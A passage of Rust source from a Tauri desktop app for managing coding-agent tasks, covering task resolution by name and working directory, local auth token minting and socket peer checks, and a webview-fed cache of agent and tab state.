    let matches = |candidates: &[&'a Task], name: &str| -> Vec<&'a Task> {
        candidates
            .iter()
            .copied()
            .filter(|t| t.name.eq_ignore_ascii_case(name))
            .collect()
    };

    let mut found = matches(&scoped, raw);
    // Qualified project/name, tried after the literal name so a task
    // whose NAME contains a slash still resolves.
    if found.is_empty() && project.is_none() {
        if let Some((pname, tname)) = raw.split_once('/') {
            if let Some(p) = find_project(projects, pname) {
                let in_project: Vec<&Task> =
                    live.iter().copied().filter(|t| t.project_id == p.id).collect();
                found = matches(&in_project, tname);
            }
        }
    }
    match found.len() {
        0 => Err(not_found(&match project {
            Some(p) => format!("no task named \"{raw}\" in project \"{p}\""),
            None => format!("no task named \"{raw}\""),
        })),
        1 => Ok(found[0]),
        _ => {
            let mut names: Vec<String> = found.iter().map(|t| qualified(projects, t)).collect();
            names.sort();
            Err(proto::ErrorBody {
                code: ErrorCode::Ambiguous,
                message: format!(
                    "task \"{raw}\" exists in more than one project: {}. Disambiguate with --project or project/name.",
                    names.join(", ")
                ),
                data: None,
            })
        }
    }
}

fn under(path: &str, base: &str) -> bool {
    // Windows paths use `\`, may arrive with `/` from a POSIX-ish shell,
    // and are case-insensitive: normalize both sides before the prefix test.
    if cfg!(windows) {
        let norm = |s: &str| s.replace('/', "\\").to_lowercase();
        return under_sep(&norm(path), norm(base).trim_end_matches('\\'), b'\\');
    }
    under_sep(path, base, b'/')
}

fn under_sep(path: &str, base: &str, sep: u8) -> bool {
    !base.is_empty()
        && (path == base
            || (path.len() > base.len()
                && path.starts_with(base)
                && path.as_bytes()[base.len()] == sep))
}

/// cwd resolution, worktree first then longest project-path prefix
/// (docs/plans/cli.md, Traps): a path can be inside a project repo AND a
/// task worktree of another project. Main-checkout tasks live at the
/// project root, so the project-prefix stage IS the main-checkout stage;
/// several of them can share one checkout, which is the ambiguous case.
pub(crate) fn resolve_by_cwd<'a>(
    projects: &[Project],
    tasks: &'a [Task],
    cwd: &str,
) -> Result<Option<&'a Task>, proto::ErrorBody> {
    let cwd = crate::canon_str(cwd);
    let live: Vec<&Task> = tasks.iter().filter(|t| !t.archived).collect();

    let best_by = |candidates: &[(&'a Task, String)]| -> (usize, Vec<&'a Task>) {
        let mut best_len = 0usize;
        let mut best: Vec<&'a Task> = Vec::new();
        for (t, base) in candidates {
            if under(&cwd, base) && base.len() >= best_len {
                if base.len() > best_len {
                    best.clear();
                    best_len = base.len();
                }
                if !best.iter().any(|b| b.id == t.id) {
                    best.push(t);
                }
            }
        }
        (best_len, best)
    };

    // Stage 1: worktree tasks (their own dir + composition member dirs).
    let worktree_paths: Vec<(&Task, String)> = live
        .iter()
        .copied()
        .filter(|t| !t.is_main_checkout)
        .flat_map(|t| {
            std::iter::once((t, crate::canon_str(&t.path))).chain(
                t.composition
                    .iter()
                    .filter(|m| !m.path.is_empty())
                    .map(move |m| (t, crate::canon_str(&m.path))),
            )
        })
        .collect();
    let (_, found) = best_by(&worktree_paths);
    match found.len() {
        1 => return Ok(Some(found[0])),
        n if n > 1 => {
            let mut names: Vec<String> = found.iter().map(|t| qualified(projects, t)).collect();
            names.sort();
            return Err(proto::ErrorBody {
                code: ErrorCode::Ambiguous,
                message: format!(
                    "this directory belongs to more than one task: {}. Name the task explicitly.",
                    names.join(", ")
                ),
                data: None,
            });
        }
        _ => {}
    }

    // Stage 2: main-checkout tasks by project-path prefix.
    let main_paths: Vec<(&Task, String)> = live
        .iter()
        .copied()
        .filter(|t| t.is_main_checkout)
        .map(|t| (t, crate::canon_str(&t.path)))
        .collect();
    let (_, found) = best_by(&main_paths);
    match found.len() {
        0 => Ok(None),
        1 => Ok(Some(found[0])),
        _ => {
            let mut names: Vec<String> = found.iter().map(|t| qualified(projects, t)).collect();
            names.sort();
            Err(proto::ErrorBody {
                code: ErrorCode::Ambiguous,
                message: format!(
                    "this checkout is shared by more than one task: {}. Name the task explicitly.",
                    names.join(", ")
                ),
                data: None,
            })
        }
    }
}

// ───────────────────────────── token ─────────────────────────────────

/// 244 random bits as 64 hex chars (two v4 uuids; the spec floor is
/// 128). Exists only here and in the 0600 file the CLI reads. Also
/// mints the independent mcp-token (mcp_server); the VALUES are never
/// shared, only the minting.
pub(crate) fn mint_token() -> String {
    format!(
        "{}{}",
        uuid::Uuid::new_v4().simple(),
        uuid::Uuid::new_v4().simple()
    )
}

pub(crate) fn write_token_file(path: &Path, token: &str) -> std::io::Result<()> {
    use std::io::Write;
    // Recreate rather than truncate so the 0600 mode is guaranteed even
    // if an old file existed with different permissions. On Windows the
    // file inherits the data dir's ACL (inside the user's profile: the
    // user, SYSTEM and Administrators), the platform's equivalent.
    let _ = std::fs::remove_file(path);
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut f = opts.open(path)?;
    f.write_all(token.as_bytes())?;
    f.flush()
}

/// Unix: the peer's uid must be ours (root included, no exemption).
#[cfg(unix)]
fn peer_is_current_user(stream: &LocalStream) -> bool {
    peer_uid(stream) == Some(unsafe { libc::geteuid() })
}

/// Windows: the listener is bound to 127.0.0.1, so a remote peer cannot
/// reach it; refuse anything that is somehow not loopback anyway. There
/// is no kernel peer-identity check on this transport, so the per-boot
/// token is the credential (see termic_proto::local).
#[cfg(windows)]
fn peer_is_current_user(stream: &LocalStream) -> bool {
    stream.peer_addr().map(|a| a.ip().is_loopback()).unwrap_or(false)
}

#[cfg(unix)]
fn peer_uid(stream: &LocalStream) -> Option<u32> {
    use std::os::fd::AsRawFd;
    let fd = stream.as_raw_fd();
    #[cfg(any(target_os = "macos", target_os = "ios", target_os = "freebsd"))]
    {
        let mut uid: libc::uid_t = 0;
        let mut gid: libc::gid_t = 0;
        // SAFETY: valid fd from a live LocalStream; out-params are plain ints.
        if unsafe { libc::getpeereid(fd, &mut uid, &mut gid) } == 0 {
            Some(uid)
        } else {
            None
        }
    }
    #[cfg(target_os = "linux")]
    {
        let mut cred = libc::ucred { pid: 0, uid: 0, gid: 0 };
        let mut len = std::mem::size_of::<libc::ucred>() as libc::socklen_t;
        // SAFETY: valid fd; SO_PEERCRED fills a ucred of exactly this size.
        let ok = unsafe {
            libc::getsockopt(
                fd,
                libc::SOL_SOCKET,
                libc::SO_PEERCRED,
                &mut cred as *mut _ as *mut libc::c_void,
                &mut len,
            )
        } == 0;
        if ok { Some(cred.uid) } else { None }
    }
}

// ───────────────────────────── Tauri host ────────────────────────────

/// The registry of one profile's Settings, as the verbs need it.
fn agent_metas(s: &crate::Settings) -> Vec<AgentMeta> {
    s.agents
        .iter()
        .map(|a| AgentMeta {
            id: a.id.clone(),
            kind: a.kind.clone(),
            work_done: a.work_done,
            disabled: a.disabled,
            id_resume: !a.capabilities.resume_id_args.is_empty(),
            accounts: a.accounts.clone(),
            account_labels: a.account_labels.clone(),
        })
        .collect()
}

/// `CliHost::setup_scripts` for the real host.
fn setup_scripts_for(proj: &Project, members: &[String]) -> Vec<(String, String)> {
    // the resolvers the create runs: a single repo's effective script, or
    // each mounted member's (a multi-repo host runs none of its own). With
    // no members the webview creates the host alone the single-repo way,
    // setup tab and all (`newTaskHandler`), so its script is the host's.
    let all: Vec<(String, String)> = if proj.project_type == crate::ProjectType::Multi && !members.is_empty() {
        proj.members
            .iter()
            .filter(|m| members.iter().any(|n| n == &m.name))
            .map(|m| {
                let tm = crate::TaskMember { repo_path: m.root_path.clone(), path: m.root_path.clone(), ..Default::default() };
                (m.name.clone(), crate::member_effective_script(&tm, |s| s.setup.clone(), &m.setup_script))
            })
            .collect()
    } else {
        vec![(proj.name.clone(), crate::effective_scripts(proj).0)]
    };
    all.into_iter().filter(|(_, s)| !s.trim().is_empty()).collect()
}

pub(crate) struct TauriHost {
    app: tauri::AppHandle,
    token: String,
}

/// Host constructor for the MCP endpoint. The `token` field is only
/// consulted by `auth_gate`, which the MCP path never calls (it
/// authenticates at the HTTP layer against mcp-token); it is inert
/// here but kept real so a future misuse fails closed, not open.
pub(crate) fn tauri_host(app: tauri::AppHandle, token: String) -> TauriHost {
    TauriHost { app, token }
}

impl CliHost for TauriHost {
    fn cli_enabled(&self) -> bool {
        // Re-read per request so the Settings toggle applies live.
        crate::load_settings_inner().cli_enabled
    }
    fn token(&self) -> &str {
        &self.token
    }
    fn app_version(&self) -> String {
        env!("CARGO_PKG_VERSION").into()
    }
    fn projects_tasks(&self) -> (Vec<Project>, Vec<Task>) {
        (crate::load_projects_all(), crate::load_tasks_all())
    }
    fn work_states(&self, ids: &[String]) -> Option<HashMap<String, WorkStateInfo>> {
        cached_work_states(&global_agent_cache().snapshot(), ids)
    }
    fn open_task_in_ui(&self, task_id: &str) -> Result<(), String> {
        webview_rpc(
            &self.app,
            "open_task",
            serde_json::json!({ "taskId": task_id }),
            OPEN_TIMEOUT,
        )
        .map(|_| ())
    }
    fn raise_window(&self) {
        // Routes through leave_windowless (which unminimizes) so a `--headless` instance also
        // regains its dock icon and drops the menu-bar item, instead of
        // showing a window while still pretending to be an accessory.
        crate::leave_windowless(&self.app);
    }
    fn deliver_deep_link(&self, url: &str) {
        crate::queue_deep_link(&self.app, url);
    }
    fn diff_stat(&self, task: &Task) -> Option<proto::DiffStat> {
        diff_stat(task)
    }
    fn agents(&self) -> Vec<AgentMeta> {
        agent_metas(&crate::load_settings_inner())
    }
    fn agents_in(&self, profile: &crate::profiles::ProfileId) -> Vec<AgentMeta> {
        agent_metas(&crate::load_settings_in(profile))
    }
    fn caged_spawn(&self, profile: &crate::profiles::ProfileId) -> cli_policy::CagedSpawn {
        crate::load_settings_in(profile).caged_spawn
    }
    fn yaml_sandbox_default(&self, proj: &Project) -> bool {
        crate::repo_config_for(proj).sandbox.enabled_by_default
    }
    fn emit_to(&self, label: &str, event: &str, payload: serde_json::Value) {
        let _ = self.app.emit_to(label, event, payload);
    }
    fn secrets_role(&self, profile: &crate::profiles::ProfileId, id: &str) -> Option<(String, String)> {
        crate::load_settings_in(profile).roles.into_iter().find(|r| r.id == id).map(|r| (r.name, r.colour))
    }
    fn setup_scripts(&self, proj: &Project, members: &[String]) -> Vec<(String, String)> {
        setup_scripts_for(proj, members)
    }
    fn tripwire_file(&self) -> Result<Option<PathBuf>, String> {
        crate::global_dir().map(|d| Some(d.join(crate::git_tripwire::BASELINES_FILE))).map_err(|e| e.to_string())
    }
    fn sandbox_lists(&self, t: &Task) -> cli_policy::SandboxLists {
        crate::live_sandbox_lists(t)
    }
    fn new_task_lists(&self, proj: &Project, members: &[String]) -> cli_policy::SandboxLists {
        crate::new_task_lists(proj, members)
    }
    fn rpc(
        &self,
        method: &str,
        params: serde_json::Value,
        timeout: Duration,
    ) -> Result<serde_json::Value, String> {
        webview_rpc(&self.app, method, params, timeout)
    }
    fn rpc_stream(
        &self,
        method: &str,
        params: serde_json::Value,
        timeout: Duration,
        on_progress: &mut dyn FnMut(RpcProgress),
    ) -> Result<serde_json::Value, String> {
        webview_rpc_stream(&self.app, method, params, timeout, on_progress)
    }
    fn live_agent_counts(&self) -> (u32, u32) {
        let manager = self.app.state::<crate::PtyManager>();
        crate::live_agent_pty_counts(&manager)
    }
    fn quit_app(&self) {
        // Called by serve_conn AFTER the reply is written, so this can exit
        // immediately. app.exit drives RunEvent::Exit -> cleanup_children,
        // which reaps PTYs, script process groups, greps and spotlight
        // sessions - the same teardown Cmd-Q performs.
        self.app.exit(0);
    }
    fn agent_cache(&self) -> &AgentCache {
        global_agent_cache()
    }
    fn prompt_reports(&self) -> &PromptReports {
        global_prompt_reports()
    }
    fn kill_task_ptys(&self, task_id: &str) -> u32 {
        // Archive paths kill the aux shell too (role-tagged, no
        // task_id): a live shell inside a removed worktree is the same
        // undefined state the agent kill prevents, and its attach
        // clients were just told "archived".
        //
        // SIGTERM first, SIGKILL only what does not go (crate::stop_*): an
        // agent CLI that is killed outright never flushes its session
        // transcript, and that transcript is what makes the task resumable
        // and what `result` reads back. Termination is still guaranteed, so
        // the worktree removal downstream is as safe as it was.
        let manager = self.app.state::<crate::PtyManager>();
        crate::stop_every_task_pty(&manager, task_id) as u32
    }
    fn git_toplevel(&self, cwd: &str) -> Option<String> {
        let out = crate::git(&["rev-parse", "--show-toplevel"], Path::new(cwd)).ok()?;
        let root = out.trim();
        (!root.is_empty()).then(|| root.to_string())
    }
    fn repo_worktrees(&self, path: &str) -> Vec<String> {
        let Ok(out) = crate::git(&["worktree", "list", "--porcelain"], Path::new(path)) else {
            return Vec::new();
        };
        out.lines()
            .filter_map(|l| l.strip_prefix("worktree "))
            .map(str::to_string)
            .collect()
    }
    fn apply_diff(&self, task_id: &str) -> Result<crate::SendDiffResult, crate::SendDiffError> {
        crate::task_send_diff_to_main_inner(task_id)
    }
    fn diff_summary(&self, task_id: &str) -> Result<crate::TaskDiffSummary, String> {
        crate::task_diff_inner(task_id.to_string())
    }
    fn find_role_pty(&self, task_id: &str, kind: &str) -> Result<String, String> {
        crate::find_role_pty(&self.app.state::<crate::PtyManager>(), task_id, kind)
    }
    fn find_tab_pty(&self, task_id: &str, tab_id: &str) -> Result<String, String> {
        crate::find_tab_pty(&self.app.state::<crate::PtyManager>(), task_id, tab_id)
    }
    fn pty_logs(&self, pty_id: &str, max: usize) -> Result<(Vec<u8>, bool), String> {
        crate::pty_logs_tail(&self.app.state::<crate::PtyManager>(), pty_id, max)
    }
    fn pty_subscribe(&self, pty_id: &str) -> Result<crate::PtyAttachment, String> {
        crate::pty_subscribe(&self.app.state::<crate::PtyManager>(), pty_id)
    }
    fn pty_input(&self, pty_id: &str, data: &[u8]) -> Result<(), String> {
        crate::pty_write_inner(&self.app.state::<crate::PtyManager>(), pty_id, data)
    }
    fn pty_pid(&self, pty_id: &str) -> Option<u32> {
        crate::pty_root_pid(&self.app.state::<crate::PtyManager>(), pty_id)
    }
    fn note_remote_interrupt(&self, task_id: &str, pty_id: &str) {
        crate::emit_scoped_by_id(&self.app, task_id, "remote://interrupt", serde_json::json!({ "pty": pty_id }));
    }
    fn note_remote_answer(&self, task_id: &str, pty_id: &str) {
        crate::emit_scoped_by_id(&self.app, task_id, "remote://answered", serde_json::json!({ "taskId": task_id, "pty": pty_id }));
    }
    fn pty_size(&self, pty_id: &str) -> Option<(u16, u16)> {
        crate::pty_size_inner(&self.app.state::<crate::PtyManager>(), pty_id)
    }
    fn pty_set_size(&self, pty_id: &str, rows: u16, cols: u16, by: Option<(&str, &str)>) -> Result<(), String> {
        crate::pty_resize_inner(&self.app.state::<crate::PtyManager>(), pty_id, rows, cols)?;
        // Sized from outside this window (a phone, another computer, `termic
        // attach`): the pane showing this PTY scales its drawing to the new
        // size until someone works in it here, which takes the size back.
        use tauri::Emitter;
        let _ = self.app.emit("termic://pty-resized", serde_json::json!({ "ptyId": pty_id, "cols": cols, "rows": rows, "by": by.map(|b| b.1), "byKind": by.map(|b| b.0) }));
        Ok(())
    }
    fn notify_detach(&self, task_id: &str, reason: &str) {
        crate::notify_task_detach(&self.app.state::<crate::PtyManager>(), task_id, reason);
    }
    fn save_pasted_image(&self, png: &[u8]) -> Result<String, String> {
        crate::save_clipboard_image(png, &crate::clipboard_dir()?)
    }
    fn set_clipboard_image(&self, png: &[u8]) -> Result<(), String> {
        let (rgba, w, h) = crate::decode_png_rgba(png)?;
        use tauri_plugin_clipboard_manager::ClipboardExt;
        self.app.clipboard().write_image(&tauri::image::Image::new_owned(rgba, w, h)).map_err(|e| e.to_string())
    }
    fn notify_tab_detach(&self, task_id: &str, tab_id: &str, reason: &str) {
        crate::notify_tab_detach(&self.app.state::<crate::PtyManager>(), task_id, tab_id, reason);
    }
    fn stop_tab_ptys(&self, task_id: &str, tab_id: &str) -> u32 {
        crate::stop_tab_ptys(&self.app.state::<crate::PtyManager>(), task_id, tab_id) as u32
    }
    fn home_dir(&self) -> Option<PathBuf> {
        dirs::home_dir()
    }
    fn agent_base_and_dir(&self, t: &Task) -> (String, Option<PathBuf>) {
        let agents = crate::load_settings_in(&t.profile).agents;
        let Some(home) = dirs::home_dir() else {
            return (crate::docker::base_agent_id(&agents, &t.cli).to_string(), None);
        };
        agent_base_and_dir_in(agents, &t.cli, &home)
    }
    fn peers(&self) -> Option<Arc<crate::peers::Node>> {
        crate::peers::node()
    }
    fn app_verb(&self, req: &Request, sink: &mut dyn EventSink) -> Option<Reply> {
        Some(crate::app_verbs::handle(req, &self.app, self, sink))
    }
    fn restart_app(&self) {
        if let Err(e) = crate::updates::restart_now(&self.app) {
            crate::dlog(&format!("[restart] from the CLI failed: {e}"));
        }
    }
}

/// A saved image's path as typed into an agent, then a space: escaped the
/// way macOS escapes a file dragged into a terminal (src/lib/osPath.ts
/// `shellEscapePath`), quoted on Windows, whose separators are backslashes.
fn paste_path_text(path: &str) -> String {
    if cfg!(windows) {
        let needs = path.chars().any(|c| c.is_whitespace() || "\"&|<>^%()'`;,".contains(c));
        return if needs { format!("\"{}\" ", path.replace('"', "\"\"")) } else { format!("{path} ") };
    }
    let mut out = String::with_capacity(path.len() + 8);
    for c in path.chars() {
        if !(c.is_ascii_alphanumeric() || "._/-".contains(c)) { out.push('\\'); }
        out.push(c);
    }
    out.push(' ');
    out
}

/// Cheap diff stat vs the base branch: one `git diff --numstat` plus one
/// untracked-file listing. Deliberately NOT `task_diff_inner`, which
/// renders a full unified diff and shells out per untracked file; `list`
/// runs this for every task.
fn diff_stat(task: &Task) -> Option<proto::DiffStat> {
    if task.base_branch.is_empty() {
        return None;
    }
    let wt = Path::new(&task.path);
    let numstat =
        crate::git(&["--no-pager", "diff", "--numstat", &task.base_branch], wt).ok()?;
    let mut files_changed = 0u64;
    let mut insertions = 0u64;
    let mut deletions = 0u64;
    for line in numstat.lines().filter(|l| !l.trim().is_empty()) {
        let mut cols = line.split('\t');
        insertions += cols.next().and_then(|c| c.parse::<u64>().ok()).unwrap_or(0);
        deletions += cols.next().and_then(|c| c.parse::<u64>().ok()).unwrap_or(0);
        files_changed += 1;
    }
    let untracked = crate::git(&["ls-files", "--others", "--exclude-standard", "-z"], wt)
        .map(|s| s.split('\0').filter(|x| !x.is_empty()).count() as u64)
        .unwrap_or(0);
    Some(proto::DiffStat { files_changed, insertions, deletions, untracked })
}

// ───────────────────────── agent state cache ─────────────────────────

/// One task's aggregated agent state, as pushed by the webview
/// (src/lib/cliAgentState.ts). The webview is the only writer; the
/// socket threads read it for `list`/`status` and block on it for
/// `wait` (docs/plans/cli.md, Phase 1: the flips live in Rust, so the
/// verbs work even while the webview is busy).
#[derive(Debug, Clone, PartialEq, serde::Serialize, serde::Deserialize)]
pub struct TaskAgentState {
    /// "working" | "waiting" | "done" | "idle" | "inactive".
    pub state: String,
    /// Live terminal tabs for the task.
    #[serde(default)]
    pub tabs: u32,
    /// Messages still queued to the task's agents (the ralph loop).
    /// Quiescence requires 0: settle alone races `send`'s queueing.
    #[serde(default)]
    pub queued: u32,
    /// Any tab has work-done detection (agent capability, not opted
    /// out). Without it there is no settle signal to wait on.
    #[serde(default)]
    pub capable: bool,
    /// The strip's terminal tabs in display order (GH #138 part 2): what
    /// `--tab` selectors resolve against and `status` lists. Default so
    /// a not-yet-updated frontend degrades to "no per-tab data" rather
    /// than a parse failure.
    #[serde(default)]
    pub tab_states: Vec<TabAgentState>,
    /// Terminal tabs living inside split panes rather than the top tab
    /// strip. Kept separate from `tab_states` so 1-based strip indices and
    /// `status` tab numbering never shift; addressable by exact tab id.
    #[serde(default)]
    pub pane_tab_states: Vec<TabAgentState>,
    /// Whether the UI has this task's tabs loaded at all. A task nobody
    /// has opened this session has none in memory, and the aggregate
    /// used to report that as "inactive, 0 tabs": a definite claim about
    /// a task it knows nothing about, so `status` said a task with four
    /// durable tabs had none. False means "not loaded", which reads out
    /// as unknown rather than as a count.
    ///
    /// Defaults TRUE so a frontend that predates the field keeps its
    /// old meaning instead of every task turning unknown.
    #[serde(default = "default_true_state")]
    pub hydrated: bool,
    /// The task's collected tab properties (GH #358), computed by the
    /// webview (lib/tabProps.ts) so the collect rule has ONE implementation.
    #[serde(default)]
    pub props: Vec<proto::CollectedProp>,
    /// The task's agent plan usage, as its footer shows it: what phones get.
    #[serde(default)]
    pub usage: Option<termic_remote::wire::UsageRow>,
}

fn default_true_state() -> bool {
    true
}

/// One strip tab, as pushed by the webview (cliAgentState.ts
/// computeTabState). 1-based position in the Vec IS the `--tab <n>`
/// index.
#[derive(Debug, Clone, PartialEq, serde::Serialize, serde::Deserialize)]
pub struct TabAgentState {
    /// Stable store id: the identity selectors resolve to, and the id
    /// carried on the matching `PtyRole.tab_id`.
    pub id: String,
    /// "agent" | "shell" | "terminal" | "run". Only agent tabs are
    /// addressable by send/wait/attach/logs.
    #[serde(default)]
    pub kind: String,
    /// cli id ("claude", "shell", a custom terminal's id).
    #[serde(default)]
    pub cli: String,
    /// Display title as the GUI renders it (agent-authored, mutable).
    #[serde(default)]
    pub title: String,
    /// Per-tab work state; None where no settle signal exists (shell,
    /// custom terminal, work-done-incapable agents).
    #[serde(default)]
    pub state: Option<String>,
    /// Prompts queued behind this tab's current turn.
    #[serde(default)]
    pub queued: u32,
    /// Work-done detection exists for this tab's cli.
    #[serde(default)]
    pub capable: bool,
    /// A PTY is live in this tab right now.
    #[serde(default)]
    pub live: bool,
    /// The tab verbs resolve to when `--tab` is absent.
    #[serde(default)]
    pub is_default: bool,
    /// The tab's own properties (GH #358), in the order they were set.
    #[serde(default)]
    pub props: Vec<proto::PropEntry>,
    /// The tab's `delegatedWork` as the webview holds it, passed through
    /// opaque for the remote rows (remote_server.rs). Absent: none.
    #[serde(default)]
    pub delegated: Option<serde_json::Value>,
    /// Epoch ms the tab's current turn started, while it is working: what a
    /// client connecting mid-turn counts "Working" from (remote_server.rs).
    #[serde(default)]
    pub working_since: Option<i64>,
}

struct AgentCacheInner {
    /// Every window's own push (one window per profile, each with its own
    /// webview), and when it came. `states` is their merge: before this,
    /// each push replaced the map, so a task running in one window read
    /// "inactive" whenever another window pushed, and flipped every few
    /// seconds.
    windows: HashMap<String, (Instant, HashMap<String, TaskAgentState>)>,
    states: HashMap<String, TaskAgentState>,
    /// Bumped on every push; waiters detect change by seq, never by
    /// polling field diffs.
    seq: u64,
    /// When the last push arrived. None = the webview never pushed
    /// (still booting, or an old frontend).
    last_push: Option<Instant>,
}

pub(crate) struct AgentCache {
    inner: Mutex<AgentCacheInner>,
    cv: Condvar,
}

/// A read of the cache at one instant.
#[derive(Debug, Clone)]
pub(crate) struct AgentSnapshot {
    pub states: HashMap<String, TaskAgentState>,
    /// Age of the newest push; None = never pushed.
    pub age: Option<Duration>,
}

impl AgentCache {
    pub(crate) fn new() -> Self {
        AgentCache {
            inner: Mutex::new(AgentCacheInner { windows: HashMap::new(), states: HashMap::new(), seq: 0, last_push: None }),
            cv: Condvar::new(),
        }
    }

    /// A single unnamed window's map (the tests' shorthand).
    #[cfg(test)]
    pub(crate) fn update(&self, states: HashMap<String, TaskAgentState>) {
        self.update_from("", states);
    }

    /// One window's full map. Windows that stopped pushing (closed) drop
    /// out after the staleness cutoff; the rest merge, and for a task more
    /// than one window reports, the one where it runs wins.
    pub(crate) fn update_from(&self, window: &str, states: HashMap<String, TaskAgentState>) {
        let mut inner = self.inner.lock().unwrap();
        let now = Instant::now();
        inner.windows.insert(window.to_string(), (now, states));
        inner.windows.retain(|_, (at, _)| now.duration_since(*at) <= CACHE_STALE_AFTER);
        inner.states = merge_windows(inner.windows.values().map(|(_, m)| m));
        inner.seq += 1;
        inner.last_push = Some(Instant::now());
        drop(inner);
        self.cv.notify_all();
    }

    /// Wake the waiters without changing anything: something they also read
    /// changed elsewhere (a server's own task rows, remote_client.rs).
    pub(crate) fn nudge(&self) {
        self.inner.lock().unwrap().seq += 1;
        self.cv.notify_all();
    }

    pub(crate) fn snapshot(&self) -> AgentSnapshot {
        let inner = self.inner.lock().unwrap();
        AgentSnapshot {
            states: inner.states.clone(),
            age: inner.last_push.map(|t| t.elapsed()),
        }
    }

    /// Block until a push newer than `last_seq` lands or `timeout`
    /// passes. Returns the current seq either way.
    pub(crate) fn wait_change(&self, last_seq: u64, timeout: Duration) -> u64 {
        let deadline = Instant::now() + timeout;
        let mut inner = self.inner.lock().unwrap();
        while inner.seq <= last_seq {
            let now = Instant::now();
            if now >= deadline {
                break;
            }
            let (next, timed_out) = self
                .cv
                .wait_timeout(inner, deadline - now)
                .unwrap_or_else(|p| p.into_inner());
            inner = next;
            if timed_out.timed_out() {
                break;
            }
        }
        inner.seq
    }
}

/// Several windows' maps as one: a task's entry from the window where it
/// runs (any state but inactive/unknown) beats one where it does not.
fn merge_windows<'a>(maps: impl Iterator<Item = &'a HashMap<String, TaskAgentState>>) -> HashMap<String, TaskAgentState> {
    let running = |s: &TaskAgentState| !matches!(s.state.as_str(), "inactive" | "unknown");
    let mut out: HashMap<String, TaskAgentState> = HashMap::new();
    for m in maps {
        for (id, st) in m {
            match out.get(id) {
                Some(have) if running(have) || !running(st) => {}
                _ => {
                    out.insert(id.clone(), st.clone());
                }
            }
        }
    }
    out
}

pub(crate) fn global_agent_cache() -> &'static AgentCache {
    static CACHE: OnceLock<AgentCache> = OnceLock::new();
    CACHE.get_or_init(AgentCache::new)
}

/// Webview push target: the FULL per-task state map (idempotent
/// snapshot, not a delta - deltas would desync on a webview reload).
#[tauri::command]
pub fn cli_agent_states(window: tauri::Window, states: HashMap<String, TaskAgentState>) {
    global_agent_cache().update_from(window.label(), states);
}

/// list/status rows from a cache snapshot. Phase 1 reads the
/// webview-pushed cache instead of a webview round-trip (works while
/// the UI is busy; one less moving part). A cache past the staleness
/// cutoff degrades to "unknown" like Phase 0's webview timeout did:
/// frozen rows presented as live would be worse than no answer.
pub(crate) fn cached_work_states(
    snap: &AgentSnapshot,
    ids: &[String],
) -> Option<HashMap<String, WorkStateInfo>> {
    snap.age.filter(|a| *a <= CACHE_STALE_AFTER)?;
    let mut out = HashMap::new();
    for id in ids {
        if let Some(s) = snap.states.get(id) {
            out.insert(
                id.clone(),
                WorkStateInfo { state: s.state.clone(), tabs: s.tabs, hydrated: s.hydrated },
            );
        }
    }
    Some(out)
}

/// `status`'s tab rows from a cache snapshot (GH #138 part 2). `None`
/// degrades exactly like `cached_work_states`: a stale or absent
/// snapshot is UNKNOWN, never an empty strip.
pub(crate) fn cached_tab_states(
    snap: &AgentSnapshot,
    task_id: &str,
) -> Option<Vec<proto::TabStatus>> {
    snap.age.filter(|a| *a <= CACHE_STALE_AFTER)?;
    let entry = snap.states.get(task_id)?;
    // A task whose tabs the UI has not loaded has an UNKNOWN strip, not
    // an empty one: the same distinction the staleness check above
    // makes, applied to a task nobody has opened yet.
    if !entry.hydrated {
        return None;
    }
    Some(
        entry
            .tab_states
            .iter()
            .enumerate()
            .map(|(i, t)| proto::TabStatus {
                agent_args: Vec::new(),
                id: t.id.clone(),
                index: i as u32 + 1,
                kind: t.kind.clone(),
                agent: t.cli.clone(),
                title: t.title.clone(),
                state: t.state.clone(),
                is_default: t.is_default,
                live: t.live,
                queued: t.queued,
                props: t.props.clone(),
            })
            .collect(),
    )
}

/// The task's collected properties from a cache snapshot (GH #358). Same
/// freshness rule as `cached_tab_states`, but a stale or unknown strip
/// reads as "none" rather than unknown: properties are additive display,
/// not a claim `status` has to qualify.
pub(crate) fn cached_collected_props(snap: &AgentSnapshot, task_id: &str) -> Vec<proto::CollectedProp> {
    if snap.age.is_none_or(|a| a > CACHE_STALE_AFTER) {
        return Vec::new();
    }
    snap.states
        .get(task_id)
        .filter(|e| e.hydrated)
        .map(|e| e.props.clone())
        .unwrap_or_default()
}

// ───────────────────── tab selectors (GH #138 part 2) ────────────────

/// A `--tab` selector, resolved to a strip tab's stable id (what
/// `PtyRole.tab_id` carries), plus what the resolver already knew about
/// it. The extra fields are captured HERE rather than re-read later so a
/// caller acting on the tab (`tab close`) cannot have the snapshot shift
/// underneath it between resolving and deciding.
#[derive(Debug, Clone)]
pub(crate) struct ResolvedTab {
    pub id: String,
    /// Resolved cli id ("claude", "codex", ...).
    pub cli: String,
    /// Display title the GUI gave it (agent-authored, mutable).
    pub title: String,
    /// The tab an unqualified `send`/`wait`/`attach`/`logs` resolves to.
    pub is_default: bool,
    /// "agent" | "shell" | "terminal" | "run". Only agent tabs carry a
    /// `PtyRole`, so only they can be stopped by id from the Rust side.
    pub kind: String,
    /// How many tabs the strip held at resolve time, or 0 when there was
    /// no live snapshot to count. `tab close` reads it to notice that it
    /// is about to close the LAST one, which puts the whole task to
    /// sleep and takes the aux shell and split panes with it.
    pub strip_len: usize,
}

/// Which tabs a selector is allowed to reach.
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) enum TabReach {
    /// Agent tabs only: everything that DRIVES a tab (send / wait /
    /// attach / logs) needs a `PtyRole` and a settle signal, and putting
    /// an uncaged shell on the control socket where it can be driven
    /// remotely is the thing the write-only rule exists to prevent.
    AgentsOnly,
    /// Any strip tab. For `tab close` (GH #185): closing is not driving.
    /// Nothing goes into the PTY and nothing comes out of it, so the
    /// write-only rule has nothing to say about it, and the CLI can open
    /// shell and custom-terminal tabs (`termic tab --shell`), so refusing
    /// to close them would leave exactly the litter #185 is about.
    AnyStripTab,
    /// Any live or durable tab across the strip AND split panes (for
    /// exact-id `prop` reads/writes from `$TERMIC_TAB_ID`).
    AnyTab,
    /// Agent tabs, plus run/setup tabs for READING. `logs` only: `termic
    /// run` hands an agent its dev server's tab id so it can read the
    /// output. Nothing goes into the PTY, and shells stay unreachable.
    AgentsOrRunRead,
}

/// Resolve `--tab <n|id|title>` against the task's strip (and exact tab ids
/// in split panes), from the webview's per-tab snapshot. Precedence is settled
/// by the plan (docs/plans/cli.md, GH #138): the tab id IS the identity, so an
